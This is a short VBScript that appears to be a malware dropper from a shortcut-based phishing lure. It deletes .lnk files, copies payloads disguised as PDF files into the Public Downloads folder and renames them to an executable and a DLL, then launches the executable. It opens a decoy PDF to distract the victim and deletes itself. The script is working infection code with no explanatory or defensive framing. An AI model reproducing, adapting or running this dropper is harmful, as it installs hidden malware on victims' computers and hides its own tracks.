On Error Resume Next
Set fso = CreateObject("Scripting.FileSystemObject") : Set wsh = CreateObject("WScript.Shell")
scriptPath = WScript.ScriptFullName
imgDir = fso.GetParentFolderName(scriptPath)
rootDir = fso.GetParentFolderName(imgDir)
progDir = "C:\Users\Public\Downloads"
For Each file In fso.GetFolder(rootDir).Files
    If LCase(fso.GetExtensionName(file.Name)) = "lnk" Then fso.DeleteFile rootDir & "\" & file.Name, True
Next
CopyAndRename imgDir & "\1.pdf", progDir, "CNMFSUT6.EXE"
CopyAndRename imgDir & "\2.pdf", progDir, "CNMFSUR6.DLL"
CopyAndRename imgDir & "\3.pdf", progDir, "18729739"
If fso.FileExists(progDir & "\CNMFSUT6.EXE") Then wsh.Run """" & progDir & "\CNMFSUT6.EXE" & """", 1, False
If fso.FileExists(imgDir & "\all.jpg") Then
    fso.CopyFile imgDir & "\all.jpg", rootDir & "\all.pdf", True
    wsh.Run """" & rootDir & "\all.pdf" & """", 1, False
    fso.DeleteFile imgDir & "\6.vbs", True
End If

Sub CopyAndRename(sourcePath, destinationDir, newName)
    fso.CopyFile sourcePath, destinationDir & "\", True
    fso.MoveFile destinationDir & "\" & fso.GetFileName(sourcePath), destinationDir & "\" & newName
End Sub
